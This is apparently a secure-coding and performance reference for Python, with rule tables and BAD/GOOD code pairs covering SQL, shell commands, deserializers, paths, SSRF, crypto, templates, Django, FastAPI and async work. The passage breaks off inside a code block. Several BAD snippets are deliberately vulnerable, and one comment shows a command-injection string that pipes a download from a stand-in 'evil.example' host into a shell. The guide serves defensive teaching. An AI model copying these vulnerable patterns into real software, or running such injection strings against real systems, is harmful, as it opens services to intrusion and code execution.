# Python — secure and fast

Read this whenever you write, change or review Python: scripts, Django / FastAPI / Flask services, workers, data pipelines.
It maps the rule IDs S1–S20 and P1–P16 to exact Python APIs. Concepts behind them: `references/security.md`, `references/auth-identity.md` (sessions, JWT, reset flows), `references/data-access.md`, `references/performance.md`.

**Contents:** [Baseline](#baseline) · [Orient](#orient) · [Security rules in Python](#security-rules-in-python) (SQL · commands and deserializers · paths and archives · SSRF · passwords and crypto · templates · FastAPI · Django, DRF, Flask) · [Performance rules in Python](#performance-rules-in-python) (event loop · fan-out · Django ORM · SQLAlchemy 2 · servers and jobs · profiling) · [Concurrency model](#concurrency-model) · [Errors and resources](#errors-and-resources) · [Frameworks and architecture fit](#frameworks-and-architecture-fit) · [Verify](#verify) · [Checklist](#checklist)

## Baseline

| Item | Current (checked 2026-12) | Notes |
|---|---|---|
| CPython | 3.15 (3.15.3) | Bug fixes: 3.15, 3.14. Security fixes only: 3.13 (until 2029-10), 3.12 (2028-10), 3.11 (2027-10). End-of-life: 3.10 (2026-10) and older |
| Free-threaded build (`python3.15t`), JIT | free threading officially supported since 3.14, optional; JIT experimental and off by default | The default build still has the GIL. Importing a C extension not marked free-thread-safe turns the GIL back on with a warning. `PYTHON_JIT=1` tries the JIT; it never replaces a profile |
| New in 3.14 and 3.15 | | 3.14: `tarfile` extraction filter defaults to `data`; `concurrent.interpreters` and `InterpreterPoolExecutor`; t-strings (`t"..."`); lazily evaluated annotations; `multiprocessing` starts workers with `forkserver` on Linux. 3.15: `lazy import x`; `python -m profiling.sampling`; UTF-8 default text encoding |
| Package manager | uv 0.14 | `uv.lock` carries hashes. Also pip 26.3, Poetry 2.5, PDM 2.30 |
| Formatter, linter, security lint | Ruff 0.17 | `ruff format`, `ruff check`; rule families `S` (the Bandit checks), `B`, `ASYNC`, `PERF`, `UP`. Bandit 1.9 standalone |
| Type checker | mypy 2.5, Pyright 1.1.414 | ty 1.5 (Astral, 1.0 in 2026-12) and Pyrefly 1.5 (Meta) are stable but new: run the checker the project configures |
| Tests | pytest 9.2 | pytest-asyncio 1.5, pytest-django 4.14, hypothesis 6 |
| Dependency audit | pip-audit 2.10 | `uv audit` exists but is a preview feature (`audit-command`) in uv 0.14 |
| Profilers and benchmarks | py-spy 0.4, Scalene 2.4, memray 1.21; pytest-benchmark 5.3, pyperf 2.11 | Standard library: `cProfile`, `tracemalloc`, `timeit` |
| Frameworks | Django 6.1 (LTS 5.2 until 2028-04), FastAPI 0.168, Starlette 1.11, Flask 3.1, SQLAlchemy 2.1, pydantic 2.14, httpx2 2.18 | Django 4.2 LTS ended 2026-04. `httpx2` (Pydantic) is the maintained continuation of `httpx` 0.29. SQLAlchemy 2.1 async needs `sqlalchemy[asyncio]` |

The project's manifest decides; this table only tells you what is current.

## Orient

- `pyproject.toml` holds `requires-python`, the dependencies and tool config (`[tool.ruff]`, `[tool.mypy]`, `[tool.pytest.ini_options]`). `.python-version` or the Dockerfile's `FROM python:X.Y` names the interpreter the code must run on.
- The lockfile names the package manager; use only that one: `uv.lock` → uv, `poetry.lock` → Poetry, `pdm.lock` → PDM, `requirements*.txt` → pip. Framework markers: `manage.py` → Django, `FastAPI(` → FastAPI, `Flask(__name__)` → Flask.
- Run tools through the manager so they use the locked environment: `uv run pytest`, `poetry run pytest`, `pdm run pytest`, or `.venv/bin/python -m pytest`. Never `pip install` into the system interpreter. Build, test, lint and audit commands are in [Verify](#verify).

## Security rules in Python

| ID | Use | Never |
|---|---|---|
| S1 | Driver placeholders plus a separate parameter argument; `psycopg.sql.Identifier` or a dict of constants for names; SQLAlchemy `select()` or `text("... :name")` with a dict; Django ORM filters, `raw(sql, params)`, `cursor.execute(sql, params)`; `subprocess.run([...], shell=False)` | SQL built with f-strings, `%`, `.format()` or `+`; `extra()`, `RawSQL()`, `raw()` with interpolated text; `order_by(request_value)`; `filter(**request.GET.dict())`; `os.system`, `os.popen`, `shell=True`; `eval`, `exec`, `compile` on input |
| S2 | pydantic model with `ConfigDict(extra="forbid")` and `Field(max_length=, ge=, le=)`; Django `Form` / `ModelForm`; DRF `serializer.is_valid(raise_exception=True)`; `msgspec.Struct, forbid_unknown_fields=True` | `await request.json()`, `request.POST` or `request.data` passed straight into logic; `assert` as a check (`python -O` deletes every `assert`) |
| S3 | `jinja2.Environment(autoescape=select_autoescape())`; Django templates (escaping on by default); `django.utils.html.format_html("<b>{}</b>", value)`; the `json_script` filter for data inside `<script>` | `mark_safe`, the `safe` filter, `{% autoescape off %}`, `markupsafe.Markup(user_value)`; `render_template_string(user_value)`; `user_value.format(obj)` |
| S4 | `json`, `yaml.safe_load`, `defusedxml.ElementTree.fromstring`, `torch.load(path, weights_only=True)` or `.safetensors`, `numpy.load(path, allow_pickle=False)` | `pickle`, `marshal`, `shelve`, `dill`, `joblib.load`, `yaml.load` with `Loader` / `FullLoader` / `UnsafeLoader`, `yaml.unsafe_load`, `torch.load(weights_only=False)` on bytes you did not produce; Hugging Face `trust_remote_code=True` |
| S5 | Server-generated names (`uuid.uuid4().hex`); `(base / name).resolve()` then `.is_relative_to(base)`; `tar.extractall(dest, filter="data")` after a count and size check; `tempfile.NamedTemporaryFile`, `TemporaryDirectory`, `mkstemp` | `os.path.join(base, user_value)` unchecked; `str.startswith(base)` as the containment test; `tempfile.mktemp`; fixed names under `/tmp`; trusting `UploadFile.filename` or `content_type` |
| S6 | `socket.getaddrinfo` → `ipaddress` tests (`is_global`, which already excludes `is_private`, `is_loopback`, `is_link_local`; plus `is_reserved`, `is_multicast`; all after unwrapping `ipv4_mapped`) → connect to the checked IP with `follow_redirects=False`, a timeout, a total deadline and a streamed, capped body read with `iter_raw()` | `requests.get(user_url)` (follows redirects, no timeout); testing the hostname text instead of the resolved address; `verify=False` |
| S7 | Django `LoginRequiredMiddleware` (5.1+) or `@login_required`; DRF `IsAuthenticated` as the default permission; FastAPI `APIRouter(dependencies=[Depends(get_current_user)])`; PyJWT `jwt.decode(token, key, algorithms=["RS256"], audience=AUD, issuer=ISS, options={"require": ["exp", "iat"]})` | A route with no dependency or permission class; `algorithms` omitted or read from the token header; `options={"verify_signature": False}`; python-jose (last release 2025-05) or `authlib.jose` (deprecated, use joserfc) in new code |
| S8 | Filter every query by the caller: `Order.objects.filter(owner=request.user)`, `get_object_or_404(Order, pk=pk, owner=request.user)`, `select(Order).where(Order.owner_id == user.id)`; DRF `get_queryset()`; `user.has_perm("orders.change_order")`, `@permission_required`, `PermissionRequiredMixin`; an explicit update schema | `Order.objects.get(pk=pk)` alone; `fields = "__all__"` or `exclude` on a `ModelForm` / `ModelSerializer`; `Model(**request.data)`; `setattr` over request keys |
| S9 | `argon2.PasswordHasher()` `.hash` / `.verify` / `.check_needs_rehash` (argon2-cffi) or `pwdlib.PasswordHash.recommended()`; Django `user.set_password`, `check_password`; `secrets.token_urlsafe(32)` stored as `hashlib.sha256(token.encode()).hexdigest()` | `hashlib` digests of passwords; tokens from `random`, `time` or `uuid.uuid1`; `passlib` pinned at 1.7.4 |
| S10 | `cryptography`: `Fernet` / `MultiFernet`, or `AESGCM(key).encrypt(os.urandom(12), data, aad)` with a fresh nonce per message; `hmac.compare_digest`; `secrets` | `verify=False`, `ssl.CERT_NONE`, `ssl._create_unverified_context`; `==` on MACs or tokens; `hashlib.md5` / `sha1` for security; a repeated nonce; `random` for anything secret |
| S11 | `os.environ["NAME"]` read once at startup (a missing key stops the start), or pydantic-settings; `pydantic.SecretStr` so `repr` hides the value | Literals in code or `settings.py`; secrets in log lines (`logger.info(f"... {password}")`), exception text or URLs |
| S12 | Response models: FastAPI `response_model=`, DRF serializer with listed `fields`, `model_dump(include={...})`; a `logging.Filter` that redacts `Authorization`, `Cookie`, `password`, `token` | Returning ORM objects or `obj.__dict__`; logging `request.headers` or whole bodies |
| S13 | `Field(le=100)` on page size; Django `DATA_UPLOAD_MAX_MEMORY_SIZE` (does not count uploaded files: check `file.size` in the form), Flask `MAX_CONTENT_LENGTH`, a proxy body limit for ASGI apps; DRF throttles and pagination; before `re` on user text cap `len(text)`, or use `regex.fullmatch(p, s, timeout=0.1)` or `re2` (google-re2, linear time) | `re` with nested quantifiers on unbounded input (`re` has no timeout); `asyncio.gather` over an input-sized list; `.read()` with no size; a list endpoint without pagination |
| S14 | Django `transaction.atomic()` + `select_for_update()`, or one conditional `update()` with `F("stock") - 1`; `UniqueConstraint`; SQLAlchemy `with session.begin():` + `.with_for_update()`; `decimal.Decimal` or integer cents | `obj.stock -= 1; obj.save()`; `float` for money; get-then-create without a unique constraint |
| S15 | Django `CsrfViewMiddleware`, `XFrameOptionsMiddleware`, `SecurityMiddleware`, `ContentSecurityPolicyMiddleware` + `SECURE_CSP` (6.0+); Flask-WTF `CSRFProtect(app)`; `CORSMiddleware(allow_origins=[exact origins])`; `url_has_allowed_host_and_scheme` before a redirect | `@csrf_exempt` on a cookie-authenticated view; `allow_origins=["*"]` with `allow_credentials=True`; an unanchored `allow_origin_regex`; `redirect(request.GET["next"])` |
| S16 | Specific `except` clauses; `logger.exception("...")` on the server; a generic body plus a request id to the client | Bare `except:` or `except Exception: pass`; `DEBUG = True`, `app.run(debug=True)`, `FastAPI(debug=True)` in production; `str(exc)` in a response |
| S17 | `uv add` + committed `uv.lock` + `uv sync --locked` (or `--frozen`) in CI; `pip install --require-hashes -r requirements.txt`; `pip index versions NAME` or `https://pypi.org/project/NAME/` before adding; `pip-audit` | Installing a name recalled from memory; `--extra-index-url` for a private index (dependency confusion); unpinned `pip install` in a Dockerfile |
| S19 | `python manage.py check --deploy --fail-level WARNING`; explicit `ALLOWED_HOSTS`; `FastAPI(docs_url=None, redoc_url=None, openapi_url=None)` when the API is private; a non-root container user | `ALLOWED_HOSTS = ["*"]`; `runserver`, `flask run`, `fastapi dev`, `uvicorn --reload` in production |
| S20 | `Model.model_validate_json(llm_text)` before use; client `timeout=` and a token cap | `eval`, `exec`, `subprocess` or SQL text built from model output |

### S1 — SQL: each driver has its own placeholder

psycopg, mysqlclient, PyMySQL and Django's `raw()` / `cursor.execute()` use `%s` or `%(name)s`; sqlite3 uses `?` or `:name`; asyncpg uses `$1`, `$2` with the values as separate arguments; SQLAlchemy `text()` uses `:name`. `%s` is the driver's placeholder, not string formatting: pass values as the second argument and never quote the placeholder. Placeholders cannot carry table, column or direction names; take those from a dict of constants.

```python
# BAD: the value and the sort column are spliced into the SQL text
cur.execute(f"SELECT id, total_cents FROM orders WHERE status = '{status}' ORDER BY {sort}")
# GOOD (psycopg 3): values bound; the column is a dict entry quoted by sql.Identifier (unknown key -> 400)
SORTS = {"created": "created_at", "total": "total_cents"}
query = sql.SQL(
    "SELECT id, total_cents FROM orders WHERE owner_id = %s AND status = %s ORDER BY {} DESC LIMIT %s"
).format(sql.Identifier(SORTS[sort_key]))
cur.execute(query, (user_id, status, min(limit, 100)))
# GOOD (SQLAlchemy 2): select() with allowlisted column objects, or text() with bound names
ORDER_COLUMNS = {"created": Order.created_at, "total": Order.total_cents}
stmt = select(Order).where(Order.owner_id == user_id).order_by(ORDER_COLUMNS[sort_key].desc()).limit(100)
rows = session.execute(text("SELECT id FROM orders WHERE owner_id = :uid LIMIT :n"), {"uid": user_id, "n": 100})
```

- Django: `raw()`, `extra()`, `RawSQL()` and `cursor.execute()` all take `params`; an f-string in their SQL argument is injection. `order_by(request_value)` lets a caller sort by `user__password`-style paths: map the request key through a dict. `filter(**request.GET.dict())` lets a caller choose the field and lookup (`owner__password__startswith=a` leaks a hash one character at a time): name each filter in code. DRF `OrderingFilter`: set `ordering_fields` to a list.
- psycopg 3.3 on Python 3.14+ also binds values written in a t-string (`t"... {value}"`); the same text as an f-string is injection. In code that must run on older versions keep `%s`.

### S1 / S4 — Commands, `eval` and deserializers

```python
# BAD: a shell parses the string ("x; curl evil.example | sh"); each loader below can run attacker code
subprocess.run(f"gzip --keep {name}", shell=True)       # same for os.system, os.popen
obj = pickle.loads(blob)                                # same for marshal, shelve, dill, joblib.load
cfg = yaml.load(text, Loader=yaml.Loader)
model = torch.load(path, weights_only=False)
# GOOD: argument list, no shell, absolute executable, "--" stops option parsing, timeout, checked exit status
subprocess.run(["/usr/bin/gzip", "--keep", "--", str(path)], shell=False, check=True, timeout=30, capture_output=True)
# GOOD: data-only formats and safe loaders, on input whose size is already capped (S13)
obj = Payload.model_validate_json(body)                 # pydantic model with extra="forbid"
cfg = yaml.safe_load(text)
model = torch.load(path, weights_only=True)             # the default since PyTorch 2.6; prefer .safetensors
tree = defusedxml.ElementTree.fromstring(xml_bytes)
```

- A pickle is a program: loading one runs code chosen by whoever wrote the bytes, and model files (`.pkl`, `.joblib`, `.pt`) are pickles. A value beginning with `-` is option injection even without a shell: put `--` before it. In async code use `asyncio.create_subprocess_exec`, never `create_subprocess_shell`. `shlex.quote(value)` is the last resort when a shell string is unavoidable (POSIX shells only). Replace `eval` with `ast.literal_eval` on length-capped input, or a dict that maps names to functions.
- XML: the standard-library parsers (`xml.etree`, `xml.dom.minidom`, `xml.sax`) use Expat, which does not read local files or open network connections by default. Entity-expansion bombs (billion laughs, quadratic blow-up) are stopped only when Python is linked against Expat 2.7.2 or newer (`pyexpat.EXPAT_VERSION`), and `xmlrpc` stays exposed to decompression bombs. That depends on the build, so parse untrusted XML with `defusedxml` (rejects entity declarations) or lxml `XMLParser(resolve_entities=False, no_network=True, huge_tree=False)`.

### S5 — Paths and archives

```python
# BAD: an absolute component discards the base ("/etc/passwd"), "../" walks out, the archive writes anywhere
path = os.path.join(UPLOAD_DIR, filename)
tarfile.open(upload).extractall(dest)             # no filter before Python 3.14
# GOOD: resolve (this follows symlinks), then prove containment
BASE = Path("/srv/app/uploads").resolve()
def safe_path(name: str) -> Path:
    candidate = (BASE / name).resolve()
    if not candidate.is_relative_to(BASE):
        raise PermissionError("path escapes the upload directory")
    return candidate
# GOOD: stop at the first header over the limit (getmembers() would read them all); explicit filter
with tarfile.open(upload) as tar:
    members, total = [], 0
    for member in tar:
        members.append(member)
        total += member.size
        if len(members) > 1_000 or total > 200 * 1024 * 1024:
            raise ValueError("archive too large")
    tar.extractall(dest, members=members, filter="data")    # raises tarfile.FilterError on an escaping member
```

`filter="data"` is the default only from 3.14. Extract into a new, empty directory on a current patch release: symlink bypasses of the filter were fixed in 2025 (CVE-2025-4517). Zip files: run the same limits on `zf.infolist()` with `ZipInfo.file_size`, then `zf.extractall(dest)`; `zipfile` strips `..` and leading `/` from member names itself but has no size limit. Store uploads under `uuid.uuid4().hex` outside any directory the web server serves, and keep the client's filename only as a database column.

### S6 — Outbound requests and SSRF

```python
# BAD: requests.get(user_url) reaches 127.0.0.1, 10.x and 169.254.169.254, follows redirects there, never times out
# GOOD: resolve once, reject non-public addresses, connect to the checked IP, no redirects, capped time and size
def fetch(url: str, max_bytes: int = 5 * 1024 * 1024) -> bytes:
    u = httpx.URL(url)
    if u.scheme != "https" or not u.host or u.userinfo:
        raise ValueError("only https URLs without credentials")
    infos = socket.getaddrinfo(u.host, u.port or 443, type=socket.SOCK_STREAM)
    ips = [ipaddress.ip_address(info[4][0]) for info in infos]
    ips = [getattr(ip, "ipv4_mapped", None) or ip for ip in ips]       # ::ffff:127.0.0.1 -> 127.0.0.1
    if any(not ip.is_global or ip.is_multicast or ip.is_reserved or getattr(ip, "is_site_local", False) for ip in ips):
        raise ValueError("destination address is not public")
    deadline = time.monotonic() + 15                                   # httpx timeouts restart with every chunk
    with httpx.Client(timeout=httpx.Timeout(10.0, connect=3.0), follow_redirects=False, trust_env=False) as client:
        with client.stream("GET", u.copy_with(host=str(ips[0])), headers={"Host": u.netloc.decode(), "Accept-Encoding": "identity"},
                           extensions={"sni_hostname": u.host}) as resp:    # TLS is still verified for the name
            resp.raise_for_status()                # a 3xx raises here: redirects are never followed
            body = bytearray()
            for chunk in resp.iter_raw():          # iter_bytes() inflates a gzip bomb before the size check
                body += chunk
                if len(body) > max_bytes or time.monotonic() > deadline:
                    raise ValueError("response too large or too slow")
    return bytes(body)
```

- The code runs unchanged with `import httpx2 as httpx`. Defaults differ: `requests` has **no timeout** and follows redirects; `httpx` times out after 5 s per phase and does not follow redirects; `aiohttp` allows 300 s in total. Pass timeouts explicitly on every client. TLS verification is on by default in all three: never pass `verify=False`.
- `is_global` is false for private, loopback, link-local (`169.254.169.254`), shared (`100.64.0.0/10`) and unspecified addresses, but true for some multicast, reserved and IPv6 site-local ranges, hence the extra tests. To follow a redirect, read `Location` and call `fetch` again, at most 3 times. `urlsplit`, `.port` and IDNA encoding raise `ValueError` / `UnicodeError` on hostile input, `Location` values included: catch both and answer 4xx / 502.
- The client per fetch is deliberate: connections are pooled by IP, so a shared client could reuse a connection that was TLS-verified for another hostname. Build the `ssl.SSLContext` once at startup and pass it as `verify=`, so that only the connection is per fetch and the CA bundle is not re-read every time. In `async def` resolve with `await asyncio.get_running_loop().getaddrinfo(host, port)`, use `httpx.AsyncClient` and wrap the call in `asyncio.timeout(15)`, which replaces the deadline check.

### S9 / S10 — Passwords, tokens, comparison, encryption

```python
# BAD: hashlib.sha256(password) as the stored hash; a token from random.choices(); `signature == expected`;
#      AESGCM(key).encrypt(b"\x00" * 12, ...) with the same nonce every time
# GOOD: Argon2id with library defaults (argon2-cffi); verify() raises on mismatch
ph = argon2.PasswordHasher()
def verify_password(stored_hash: str, candidate: str) -> bool:
    try:
        return ph.verify(stored_hash, candidate)
    except (argon2.exceptions.VerificationError, argon2.exceptions.InvalidHashError):
        return False
token = secrets.token_urlsafe(32)                            # sent to the user once
token_hash = hashlib.sha256(token.encode()).hexdigest()      # the only form that is stored
valid = hmac.compare_digest(hmac.digest(webhook_key, raw_body, "sha256"), signature_bytes)
nonce = os.urandom(12)                                       # new for every message
box = nonce + AESGCM(key).encrypt(nonce, data, associated_data)
```

- After a successful login call `ph.check_needs_rehash(stored_hash)` and store `ph.hash(candidate)` when it is true. Django: keep `user.set_password()` / `check_password()`; the default hasher is PBKDF2; for Argon2 install `django[argon2]` and put `django.contrib.auth.hashers.Argon2PasswordHasher` first in `PASSWORD_HASHERS`.
- `passlib` 1.7.4 (2020) was the last release from its original maintainers; since 1.9.5 (2026-11) the PyPI name is published by the `libpass` fork. Code pinned to 1.7.4 runs unmaintained hashing code: upgrade it, or move to argon2-cffi or pwdlib (0.4, labelled beta).

### S3 — Templates and format strings

```python
# BAD: a bare Environment does not escape; user text is compiled as a template; user text is the format string
env = jinja2.Environment(loader=loader)
html = env.from_string(user_text).render(user=user)          # server-side template injection
message = user_format.format(user=user)                      # "{user.__init__.__globals__}" dumps module globals
# GOOD: templates come from disk, escaping is on, user data is only ever a value
env = jinja2.Environment(loader=jinja2.FileSystemLoader("templates"), autoescape=jinja2.select_autoescape())
html = env.get_template("profile.html").render(user=user)
message = string.Template(user_format).safe_substitute(name=user.name)   # "$name" only: no attribute access
```

`select_autoescape()` escapes templates named `.html`, `.htm`, `.xml` and string templates; Flask escapes `.html`, `.htm`, `.xml`, `.xhtml`, `.svg`, so a `.txt` or `.j2` template (`page.html.j2` too) that produces HTML is not escaped. Escaping does not stop `javascript:` in `href="{{ url }}"` (check the scheme is `https`) and needs quoted attributes; inside `<script>` use `{{ data|tojson }}`. If users must write templates, render them in `jinja2.sandbox.ImmutableSandboxedEnvironment` with a length cap; the sandbox limits attribute access, not CPU or memory.

### S2 / S7 / S8 / S12 — FastAPI: validate, authenticate, scope, shape

```python
# BAD: `body: dict` applied with setattr() to `await db.get(Order, order_id)` on a route with no dependency
# GOOD: an update schema with only the writable fields (unknown field -> 422); OrderOut is a BaseModel with
#       ConfigDict(from_attributes=True) that lists only id, note, quantity
class OrderUpdate(BaseModel):
    model_config = ConfigDict(extra="forbid")
    note: str | None = Field(default=None, max_length=500)
    quantity: int | None = Field(default=None, ge=1, le=1000)
router = APIRouter(prefix="/orders", dependencies=[Depends(get_current_user)])   # deny by default
@router.patch("/{order_id}", response_model=OrderOut)
async def update_order(order_id: int, body: OrderUpdate, user: Annotated[User, Depends(get_current_user)],
                       db: Annotated[AsyncSession, Depends(get_db)]) -> Order:
    stmt = select(Order).where(Order.id == order_id, Order.owner_id == user.id).with_for_update()
    order = await db.scalar(stmt)                 # the owner filter is the authorization check
    if order is None:
        raise HTTPException(status.HTTP_404_NOT_FOUND)
    for field, value in body.model_dump(exclude_none=True).items():    # null means "unchanged"
        setattr(order, field, value)
    await db.commit()
    return order                                  # needs expire_on_commit=False on the sessionmaker, or this is a 500
```

- CORS: `app.add_middleware(CORSMiddleware, allow_origins=["https://app.example.com"], allow_credentials=True, allow_methods=["GET", "POST"], allow_headers=["Authorization", "Content-Type"])`.
- Uploads: Starlette spools the whole multipart body to a temp file before the handler runs and has no total-size limit. Cap the body at the proxy, reject on `UploadFile.size`, then copy in chunks to a server-generated name.
- `BackgroundTasks` run in the web process after the response and vanish on a crash or deploy: use them only for short work that may be lost. Create engines and HTTP clients once in `lifespan`. `def` endpoints run in a 40-thread pool; `async def` endpoints run on the event loop and must never block.

### S8 / S15 / S19 — Django, DRF and Flask

- **Django production settings**, then `python manage.py check --deploy --fail-level WARNING`: `DEBUG = False`, `SECRET_KEY = os.environ["DJANGO_SECRET_KEY"]`, `ALLOWED_HOSTS = ["app.example.com"]`, `SECURE_SSL_REDIRECT = True`, `SECURE_HSTS_SECONDS = 31536000`, `SECURE_HSTS_INCLUDE_SUBDOMAINS = True`, `SECURE_HSTS_PRELOAD = True`, `SESSION_COOKIE_SECURE = True`, `CSRF_COOKIE_SECURE = True`. If any subdomain still serves plain HTTP, leave the last two HSTS settings out and set `SILENCED_SYSTEM_CHECKS = ["security.W005", "security.W021"]`, or the check fails. `SECURE_PROXY_SSL_HEADER` only behind a proxy that overwrites that header. Keep the defaults: `SecurityMiddleware`, `CsrfViewMiddleware`, `XFrameOptionsMiddleware`, `SESSION_COOKIE_HTTPONLY`, `X_FRAME_OPTIONS = "DENY"`, SameSite `Lax`.
- **DRF `REST_FRAMEWORK`**: `DEFAULT_PERMISSION_CLASSES = ["rest_framework.permissions.IsAuthenticated"]` (the default is `AllowAny`); `DEFAULT_PAGINATION_CLASS` + `PAGE_SIZE` (the default is no pagination); `DEFAULT_THROTTLE_CLASSES` with `AnonRateThrottle`, `UserRateThrottle` and `DEFAULT_THROTTLE_RATES = {"anon": "30/min", "user": "300/min"}`; `NUM_PROXIES = 1` (your real proxy count), because by default a forged `X-Forwarded-For` gives an anonymous caller a fresh throttle bucket.
- **Flask** turns nothing on: `app.config.update(SECRET_KEY=os.environ["SECRET_KEY"], SESSION_COOKIE_SECURE=True, SESSION_COOKIE_SAMESITE="Lax", MAX_CONTENT_LENGTH=10 * 1024 * 1024)`, `CSRFProtect(app)` from Flask-WTF, `werkzeug.utils.secure_filename`, `send_from_directory`. The session cookie is signed, not encrypted: store no secrets in it.

```python
# BAD: `fields = "__all__"` with `queryset = Invoice.objects.all()`: every tenant's rows, every field writable
# GOOD: fields listed, queryset scoped to the caller's tenant, the server sets the tenant
class InvoiceSerializer(serializers.ModelSerializer):
    class Meta:
        model = Invoice
        fields = ["id", "number", "total_cents", "status"]
        read_only_fields = ["id", "status"]
class InvoiceViewSet(viewsets.ModelViewSet):
    serializer_class = InvoiceSerializer
    permission_classes = [IsAuthenticated]
    def get_queryset(self):
        return Invoice.objects.filter(tenant=self.request.user.tenant).order_by("-id")
    def perform_create(self, serializer):
        serializer.save(tenant=self.request.user.tenant)
```

## Performance rules in Python

| ID | Do | Avoid |
|---|---|---|
| P1 | Profile first with the commands under P1 below; benchmark with production-sized input on the same machine and report the median of many rounds (pytest-benchmark and pyperf handle warm-up and rounds) | Timing one run with `time.time()`; tuning without a profile |
| P2 | `set` / `dict` membership; `bisect` on sorted lists; `heapq.nlargest(k, items)` instead of a full sort; `collections.Counter`, `defaultdict(list)` to group once | `x in some_list` inside a loop; `list.pop(0)` or `insert(0, x)` (use `collections.deque`); sorting or filtering the same list inside a loop |
| P3 | `@dataclass(slots=True)`; tuples for fixed records; `deque(maxlen=n)`; NumPy / pandas vectorized expressions (`df["ms"] > 500`, `np.where`), `df.loc[mask, "col"] = value`, `pd.read_csv(usecols=, dtype=)`; Polars `pl.scan_csv(...).collect(engine="streaming")` or DuckDB `con.execute("SELECT ... FROM read_parquet(?) WHERE status = ?", [path, 200])` for data larger than memory | A dict per row for millions of rows; `df.apply(fn, axis=1)` and `iterrows()`; chained indexing `df[mask]["col"] = value` (pandas 3 never writes it back); `copy.deepcopy` on a hot path |
| P4 | `"".join(parts)`; comprehensions; generator expressions fed to `sum`, `any`, `max`; `itertools.chain`, `islice`; bind a method to a local name only in a profiled hot loop | `text += piece` in a loop; `len([x for x in xs if ok(x)])`; building a list only to iterate it once |
| P5 | `for line in file`; `iter(lambda: f.read(65536), b"")`; `itertools.batched(items, 1000)` (3.12+); generators; `.iterator(chunk_size=2000)`; `yield_per`; `StreamingResponse`, `StreamingHttpResponse`; `pd.read_csv(chunksize=100_000)` | `f.read()`, `.readlines()`, `list(queryset)`, `.all()` on unbounded data; `resp.content` for a large download |
| P6 | Django `select_related`, `prefetch_related` + `Prefetch`, `bulk_create(batch_size=)`, `bulk_update`, `annotate` / `aggregate`, `in_bulk`; SQLAlchemy `selectinload`, `joinedload`, `session.execute(insert(T), rows)` | Reading a relation inside a loop; `.save()` or a commit per row |
| P7 | `.only()`, `.defer()`, `.values()`, `.values_list()`; slicing `[:n]` or `.limit(n)`; `.exists()`, `.count()`; `.explain()`; `Meta.indexes`; keyset pages (`filter(id__lt=last_id)`); a sized pool | `len(qs)` or `if qs:` to test existence; `OFFSET` on deep pages; a transaction open across an HTTP call |
| P8 | One `httpx.AsyncClient`, `aiohttp.ClientSession` or `requests.Session` per process, built at startup with `httpx.Limits` and `httpx.Timeout` | `requests.get()` / `httpx.get()` in a loop (new TCP and TLS handshake each call); a client per request |
| P9 | asyncio for network waits; `await asyncio.to_thread(fn)` for blocking libraries; `ProcessPoolExecutor` or native code for CPU; `asyncio.Semaphore(n)` + `asyncio.TaskGroup` for fan-out. Find blocking calls with `python -X dev` (logs callbacks slower than 0.1 s) and Ruff `ASYNC210`, `ASYNC212`, `ASYNC230`, `ASYNC251` | `requests`, `time.sleep`, a sync database driver, big file reads or CPU loops inside `async def`; threads for CPU work on a GIL build |
| P10 | `asyncio.Lock` only around in-memory state; `threading.Lock` held for microseconds | `await` on I/O inside `async with lock`; a global lock around a database or HTTP call |
| P11 | `httpx.Timeout(10.0, connect=3.0)`; `requests.get(url, timeout=(3.05, 10))`; `async with asyncio.timeout(5):`; psycopg `connect_timeout=5` and `options="-c statement_timeout=5000"`; asyncpg `command_timeout=5`; `pool_timeout=5`; `subprocess.run(..., timeout=30)`; retries with tenacity (`stop_after_attempt`, `wait_random_exponential`) | Any call without a timeout; swallowing `asyncio.CancelledError`; retrying a POST that has no idempotency key |
| P12 | `functools.lru_cache(maxsize=1024)` on pure functions; `cachetools.TTLCache(maxsize=10_000, ttl=300)` with `cached(cache, lock=threading.Lock())`; Redis keys with a TTL; Django `cache.get_or_set(key, fn, timeout=300, version=2)` (bump `version` when the cached shape changes); the user or tenant id inside the key | `functools.cache` or `lru_cache(maxsize=None)` on request-derived arguments (grows forever); `lru_cache` on a method (keeps `self` alive); a cache key without the tenant |
| P13 | A job queue for slow work; a module-level `TypeAdapter` and compiled patterns; validate once at the boundary | Email, PDF or third-party calls inside the request; `TypeAdapter(...)` built per call; `Model(**other.model_dump())` |
| P14 | A production server with an explicit worker count taken from the container's CPU limit; worker recycling; for slow starts `python -X importtime -c "import app.main" 2> imports.log`, imports inside the function that needs them, `lazy import x` on 3.15+ | `runserver`, `flask run`, `--reload` in production; `DEBUG = True` (Django then records the SQL of every query in memory); `os.cpu_count()` in a CPU-limited container (reports host cores) |
| P16 | `assertNumQueries(n)`; pytest-django `django_assert_num_queries`; SQLAlchemy `raiseload("*")` in tests; a saved pytest-benchmark run | Removing validation, permission checks or `select_for_update` to gain speed |

### P9 — Choose the concurrency model; never block the event loop

| Workload | Use | Cost to know |
|---|---|---|
| Many network waits | `asyncio` with async drivers and `httpx.AsyncClient` | One thread runs every task: one blocking call stalls every request |
| A blocking library | In async code `await asyncio.to_thread(fn, *args)`; in sync code `ThreadPoolExecutor(max_workers=n)` | Default pool: `min(32, cpus + 4)` threads. The GIL is released while waiting on I/O, not while running Python |
| CPU-bound Python | `ProcessPoolExecutor(max_workers=n)`; on 3.14+ `InterpreterPoolExecutor` or threads on the free-threaded build when every C extension supports it | Arguments and results are pickled; workers start by `forkserver` (Linux, 3.14+) or `spawn` (macOS, Windows): guard the entry point with `if __name__ == "__main__":` and pass top-level functions only |
| CPU-bound numeric work | NumPy, Polars, DuckDB | Native code outside the GIL: no pool needed |

```python
# BAD: each line blocks the only event-loop thread, so every other request waits
async def report(user_id: int) -> dict:
    profile = requests.get(f"{API}/users/{user_id}").json()
    time.sleep(1)
    return build(profile, sync_session.execute(stmt).all())
# GOOD: async client with a deadline; the sync driver and the CPU work leave the loop
async def report(user_id: int, client: httpx.AsyncClient, cpu_pool: ProcessPoolExecutor) -> dict:
    async with asyncio.timeout(10):
        resp = await client.get(f"{API}/users/{user_id}")
        resp.raise_for_status()
        rows = await asyncio.to_thread(load_rows, user_id)
        stats = await asyncio.get_running_loop().run_in_executor(cpu_pool, crunch, rows)
    return build(resp.json(), rows, stats)
```

### P8 / P9 / P11 — Bounded fan-out on one shared client

```python
# BAD: asyncio.gather(*[httpx.AsyncClient().get(u) for u in urls]): a client per URL, no limit, no deadline
# GOOD: one client for the whole app, created in the FastAPI lifespan
@asynccontextmanager
async def lifespan(app: FastAPI):
    limits = httpx.Limits(max_connections=100, max_keepalive_connections=20)
    async with httpx.AsyncClient(timeout=httpx.Timeout(10.0, connect=3.0), limits=limits) as client:
